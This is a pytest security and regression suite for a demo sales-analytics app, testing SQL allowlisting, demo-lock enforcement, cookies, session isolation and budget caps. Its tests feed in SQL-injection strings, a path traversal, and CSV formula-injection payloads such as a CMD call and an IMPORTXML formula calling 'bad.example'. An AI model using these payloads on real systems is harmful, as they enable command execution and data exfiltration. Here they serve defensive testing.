"""Comprehensive offline pytest suite for GrowthPilot AI (Stage 4 Security & Regression).

Covers:
- All 10 canonical BigQuery Standard SQL queries on DuckDB + independent math checks
- Deployment-level PUBLIC_DEMO_LOCK & unauthorized live-mode activation attempts
- Secure cookie configuration & visitor session isolation + resource limits
- SQL allowlist enforcement & SQL injection attempts
- Fabricated evidence references & recorded trace input-hash invalidation
- Financial/media zero-denominator, inventory cap, and invalid statistical inputs
- CSV formula injection neutralization & Pydantic input validation
- Cumulative budget ($5.00) and attempt (200) ledger hard-stop guardrails
- Credential & repository hygiene
"""

from __future__ import annotations

import os
import subprocess
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from backend.ai.service import AIService, CumulativeUsageLedger, canonical_sha256, validate_signal_citations
from backend.analytics.sql_runner import AnalyticsRunner, QUERY_CATALOG
from backend.engines.experiments import analyze_experiment
from backend.engines.icp_scorer import ICPWeights, score_account_icp
from backend.engines.media_planner import NON_GUARANTEE_DISCLAIMER, simulate_media_plan
from backend.engines.product_ops import (
    calculate_rice,
    load_routing,
    route_feedback_item,
    sanitize_csv_cell,
    validate_feedback_triage,
    validate_release_briefing,
)
from backend.main import app
from evals.run_eval import run_evaluation
from evals.verify_commercial_math import verify_all

ROOT_DIR = Path(__file__).resolve().parent.parent
client = TestClient(app, base_url="https://testserver")


def test_all_10_commercial_sql_queries_execute_cleanly():
    runner = AnalyticsRunner(backend="duckdb")
    for qid in QUERY_CATALOG:
        res = runner.execute_allowlisted(qid)
        assert res["row_count"] > 0, f"{qid} returned 0 rows"
        assert res["is_local_emulation"] is True
        assert "DuckDB" in res["engine_badge"]


def test_independent_commercial_math_matches_sql():
    res = verify_all()
    assert res["all_independent_checks_passed"] is True


def test_sql_allowlist_blocks_injection_attempts():
    bad_ids = [
        "DROP_TABLE_USERS",
        "01_qualified_pipeline_coverage; DROP TABLE campaigns; --",
        "../README",
        "SELECT * FROM advertiser_accounts",
    ]
    for bad in bad_ids:
        res = client.get(f"/api/sql/queries/{bad}")
        assert res.status_code in {404, 422}


def test_public_demo_lock_cannot_be_overridden_by_env_or_requests(monkeypatch):
    # Even if DEMO_MODE=live and ALLOW_LIVE_AI=true, PUBLIC_DEMO_LOCK=true forces replay & duckdb.
    monkeypatch.setenv("PUBLIC_DEMO_LOCK", "true")
    monkeypatch.setenv("DEMO_MODE", "live")
    monkeypatch.setenv("ALLOW_LIVE_AI", "true")
    monkeypatch.setenv("ANALYTICS_BACKEND", "bigquery")

    svc = AIService(mode="live")
    assert svc.mode == "replay"
    with pytest.raises(PermissionError):
        svc.call_live_structured("test", "sys", "usr", {"type": "object"})

    runner = AnalyticsRunner(backend="bigquery")
    assert runner.backend == "duckdb"

    # Visitor HTTP attempts with query params / headers cannot activate live AI or BigQuery
    res = client.get(
        "/api/meta?demo_mode=live&allow_live_ai=true&analytics_backend=bigquery",
        headers={"X-Demo-Mode": "live", "X-Analytics-Backend": "bigquery"},
    )
    assert res.status_code == 200
    body = res.json()
    assert body["public_demo_lock"] is True
    assert body["live_ai_enabled"] is False
    assert body["analytics_backend"] == "duckdb"


def test_cookie_security_attributes(monkeypatch):
    monkeypatch.setenv("COOKIE_SECURE", "true")
    fresh_client = TestClient(app, base_url="https://testserver")
    # Sessions are created only by state-changing requests (read-only requests never allocate one).
    res = fresh_client.post("/api/session/reset")
    set_cookie = res.headers.get("set-cookie", "").lower()
    assert "gp_session_id=" in set_cookie
    assert "httponly" in set_cookie
    assert "samesite=lax" in set_cookie
    assert "secure" in set_cookie


def test_icp_scoring_and_sparse_evidence_flag():
    strong_acc = {"vertical": "DMO", "annual_media_potential_usd": 450000}
    strong_sigs = [{"signal_date": "2026-11-20", "strength_score": 92}]
    s_res = score_account_icp(strong_acc, strong_sigs, 0.42, ICPWeights())
    assert s_res["recommended_tier"] == "Tier A"
    assert s_res["has_sufficient_evidence"] is True

    sparse_acc = {"vertical": "DMO", "annual_media_potential_usd": 450000}
    sparse_res = score_account_icp(sparse_acc, [], 0.45, ICPWeights())
    assert sparse_res["has_sufficient_evidence"] is False
    assert sparse_res["recommended_tier"] == "Tier C"


def test_media_plan_edge_cases_inventory_cap_and_zero_denominators():
    seg = {
        "segment_id": "SEG-01",
        "segment_name": "Test Segment",
        "travel_vertical": "DMO",
        "realized_ecpm": 20.0,
        "realized_ctr": 0.01,
        "realized_cvr": 0.005,
        "avg_booking_value_usd": 1000.0,
        "trailing_3m_searches": 3_000_000,
        "historical_campaigns": 5,
    }
    sim = simulate_media_plan(seg, budget_usd=50_000.0, flight_weeks=8, placement_mix="app_native_search")
    base = sim["scenarios"]["base"]
    assert base["unconstrained_impressions"] == 2_500_000
    assert base["estimated_impressions"] == 2_500_000
    assert base["inventory_capped"] is False
    assert base["estimated_cpc_usd"] is not None
    assert sim["disclaimer"] == NON_GUARANTEE_DISCLAIMER

    # Inventory cap triggers on very large budget over short window
    capped = simulate_media_plan(seg, budget_usd=500_000.0, flight_weeks=1, placement_mix="app_native_search")
    assert capped["scenarios"]["base"]["inventory_capped"] is True
    assert capped["scenarios"]["base"]["effective_spend_usd"] < 500_000.0

    # Zero CTR / CVR handled without ZeroDivisionError
    zero_seg = {**seg, "realized_ctr": 0.0, "realized_cvr": 0.0}
    z_sim = simulate_media_plan(zero_seg, budget_usd=20_000.0, flight_weeks=4)
    assert z_sim["scenarios"]["base"]["estimated_cpc_usd"] is None
    assert z_sim["scenarios"]["base"]["estimated_cpa_usd"] is None

    with pytest.raises(ValueError):
        simulate_media_plan(seg, budget_usd=0.0, flight_weeks=4)
    with pytest.raises(ValueError):
        simulate_media_plan(seg, budget_usd=10_000.0, flight_weeks=0)


def test_experiment_statistical_causal_and_invalid_input_guardrails():
    # Stage 6: significant but below the planned 394/arm -> Iterate (replicate), not Scale.
    sig_underpowered = analyze_experiment({
        "experiment_id": "T-1",
        "design_type": "randomized",
        "status": "Completed",
        "control_n": 340,
        "control_conv": 24,
        "treatment_n": 345,
        "treatment_conv": 45,
    })
    assert sig_underpowered["verdict_code"] == "iterate"
    assert sig_underpowered["verdict_reason_code"] == "significant_underpowered"
    assert sig_underpowered["causal_warning"] is None

    winner = analyze_experiment({
        "experiment_id": "T-1b",
        "design_type": "randomized",
        "status": "Completed",
        "control_n": 500,
        "control_conv": 35,
        "treatment_n": 500,
        "treatment_conv": 65,
    })
    assert winner["verdict_code"] == "scale"

    obs = analyze_experiment({
        "experiment_id": "T-2",
        "design_type": "observational",
        "control_n": 200,
        "control_conv": 10,
        "treatment_n": 200,
        "treatment_conv": 50,
    })
    assert obs["verdict_code"] == "observational_locked"
    assert obs["causal_warning"] is not None

    with pytest.raises(ValueError):
        analyze_experiment({"control_n": 0, "control_conv": 0, "treatment_n": 100, "treatment_conv": 10})
    with pytest.raises(ValueError):
        analyze_experiment({"control_n": 50, "control_conv": 60, "treatment_n": 50, "treatment_conv": 10})
    with pytest.raises(ValueError):
        analyze_experiment({"control_n": 50, "control_conv": -1, "treatment_n": 50, "treatment_conv": 10})


def test_citation_product_ops_and_csv_formula_sanitization():
    warnings = validate_signal_citations(["Claim citing [SIG-999]"], {"SIG-001"})
    assert any("SIG-999" in w for w in warnings)

    triage_warnings = validate_feedback_triage(
        [{"feedback_id": "FB-1"}],
        [{"theme": "Bad Theme", "item_ids": ["FB-1", "FB-999"]}],
        [{"feedback_id": "FB-1"}],
    )
    assert any("FB-999" in w for w in triage_warnings)

    routing = load_routing()
    assert route_feedback_item("Unclear", routing)["owner"] == "Product Ops (manual review)"
    assert calculate_rice(10, 3.0, 0.8, 2.0) == 12.0
    with pytest.raises(ValueError):
        calculate_rice(10, 3.0, 0.8, 0.0)

    # CSV formula injection neutralization
    assert sanitize_csv_cell("=CMD|' /C calc'!A0").startswith("'")
    assert sanitize_csv_cell("+SUM(A1:A5)").startswith("'")
    assert sanitize_csv_cell("@HYPERLINK(1)").startswith("'")
    assert sanitize_csv_cell("Normal advertiser note") == "Normal advertiser note"

    rel_warnings = validate_release_briefing(
        {"customer_release_notes": [{"change_id": "INT-1"}], "briefings": {}, "needs_info": []},
        {"changes": [{"id": "INT-1", "internal_only": True}, {"id": "PUB-1", "internal_only": False}]},
    )
    assert any("leaked" in w for w in rel_warnings)
    assert any("PUB-1" in w for w in rel_warnings)


def test_recorded_trace_invalidated_when_inputs_change():
    svc = AIService(mode="replay")
    fake_sha = canonical_sha256({"different": "payload"})
    svc._traces = {
        "account_briefs": {
            "ACC-001": {
                "input_sha256": fake_sha,
                "payload": {"executive_summary": "STALE TRACE SHOULD NOT BE REUSED"},
                "provenance": {"model": "claude-sonnet-4-5-20250929", "captured_at": "2026-11-29T00:00:00Z"},
            }
        }
    }
    acc = {"account_id": "ACC-001", "account_name": "Visit Cascadia", "vertical": "DMO", "annual_media_potential_usd": 420000, "owner_rep": "Maya Lin"}
    contacts = [{"full_name": "Claire Bennett", "role_title": "VP Media"}]
    signals = [{"signal_id": "SIG-001", "signal_type": "search_demand_spike", "signal_date": "2026-11-20", "evidence_text": "Search rose 44%.", "strength_score": 92}]
    icp = score_account_icp(acc, signals, 0.44)
    seg = {"segment_id": "SEG-01", "segment_name": "PNW Flyers", "origin_region": "US West", "benchmark_cpm": 18.5}
    res = svc.generate_account_brief_and_outreach(acc, contacts, signals, icp, seg)
    # Must NOT reuse stale trace whose input_sha256 does not match!
    assert res["provenance"]["trace_verified_sha"] is False
    assert "STALE TRACE" not in res["payload"]["executive_summary"]


def test_budget_and_attempt_ledger_hard_stops_before_dispatch(tmp_path):
    ledger = CumulativeUsageLedger(ledger_path=tmp_path / "ledger.json", max_budget_usd=0.005, max_attempts=2)
    ledger.record_attempt("test", "claude-sonnet-4-5-20250929", "ok", 1000, 300, 100.0)
    # Next call projected cost exceeds $0.005 cap
    with pytest.raises(RuntimeError, match="exceed authorized"):
        ledger.check_before_dispatch("claude-sonnet-4-5-20250929", 2000, 500)

    ledger2 = CumulativeUsageLedger(ledger_path=tmp_path / "ledger2.json", max_budget_usd=5.0, max_attempts=1)
    ledger2.record_attempt("test", "claude-haiku-4-5-20251001", "ok", 100, 50, 50.0)
    with pytest.raises(RuntimeError, match="attempt cap"):
        ledger2.check_before_dispatch("claude-haiku-4-5-20251001", 100, 50)


def test_session_isolation_and_resource_limits():
    visitor_a = TestClient(app, base_url="https://testserver")
    visitor_b = TestClient(app, base_url="https://testserver")
    res_a = visitor_a.post(
        "/api/demand/outreach/DRF-ACC-001/decision",
        json={"account_id": "ACC-001", "status": "approved_for_export"},
    )
    assert res_a.status_code == 200

    brief_b = visitor_b.post("/api/demand/accounts/ACC-001/brief").json()
    assert brief_b["approval_status"] == "draft"

    brief_a = visitor_a.post("/api/demand/accounts/ACC-001/brief").json()
    assert brief_a["approval_status"] == "approved_for_export"

    # CSV formula injection sanitized on feedback submission
    fb_res = visitor_b.post(
        "/api/product/feedback",
        json={
            "account_id": "ACC-008",
            "submitted_by": "=EVIL",
            "submitted_by_team": "Sales",
            "feedback_type": "bug",
            "product_area": "Ad Ops & Trafficking",
            "urgency": "low",
            "feedback_text": "=IMPORTXML('http://bad.example','//a') creative sizing issue",
        },
    )
    assert fb_res.status_code == 200
    assert fb_res.json()["submitted_by"].startswith("'")
    assert fb_res.json()["feedback_text"].startswith("'")

    # Reset Visitor A rotates the session and returns cleanly to draft
    old_cookie = visitor_a.cookies.get("gp_session_id")
    visitor_a.post("/api/session/reset")
    assert visitor_a.cookies.get("gp_session_id") != old_cookie
    brief_a_after = visitor_a.post("/api/demand/accounts/ACC-001/brief").json()
    assert brief_a_after["approval_status"] == "draft"


def test_credential_hygiene():
    ignore_check = subprocess.run(["git", "check-ignore", ".env"], cwd=ROOT_DIR, capture_output=True, text=True)
    assert ignore_check.returncode == 0
    # Ensure no tracked/example env file contains real Anthropic key prefix
    env_example = (ROOT_DIR / ".env.example").read_text(encoding="utf-8")
    assert "sk-ant-api03-" not in env_example


def test_genuine_recorded_claude_traces_and_10_of_10_bigquery_manifest():
    # Verify recorded historical Claude traces serve cleanly in public demo replay mode
    brief_acc1 = client.post("/api/demand/accounts/ACC-001/brief").json()
    assert brief_acc1["provenance"]["mode"] == "recorded_claude_trace"
    assert brief_acc1["provenance"]["trace_verified_sha"] is True
    assert brief_acc1["validation_warnings"] == []

    brief_sparse = client.post("/api/demand/accounts/ACC-043/brief").json()
    assert brief_sparse["provenance"]["mode"] == "recorded_claude_trace"
    assert brief_sparse["payload"]["sparse_evidence_flag"] is True

    releases = client.get("/api/product/releases").json()["releases"]
    assert releases[0]["provenance"]["mode"] == "recorded_claude_trace"
    assert releases[0]["provenance"]["trace_verified_sha"] is True
    assert releases[0]["validation_warnings"] == []

    # Stage 4 executed all 10 historical query versions; 01 and 09 were corrected and re-verified in Stage 6.
    # A query counts as verified only if evidence matches its CURRENT SQL and input-data hashes.
    meta = client.get("/api/meta").json()
    assert meta["bigquery_manifest"]["historical_executed_query_count"] == 10
    assert meta["bigquery_manifest"]["verified_query_count"] == 10
    assert meta["bigquery_manifest"]["pending_revalidation_queries"] == []
    assert meta["bigquery_manifest"]["stage6_revalidated_queries"] == [
        "01_qualified_pipeline_coverage",
        "09_revenue_forecast_scenarios",
    ]
    sql_list = client.get("/api/sql/queries").json()["queries"]
    assert len(sql_list) == 10
    assert all(q["bigquery_verified"] for q in sql_list)


def test_offline_regression_evaluation_gates_pass(tmp_path):
    report = run_evaluation(mode="replay", split="heldout", out_dir=tmp_path)
    assert report["all_gates_passed"] is True
    assert report["budget_telemetry"]["total_cost_usd"] == 0.0
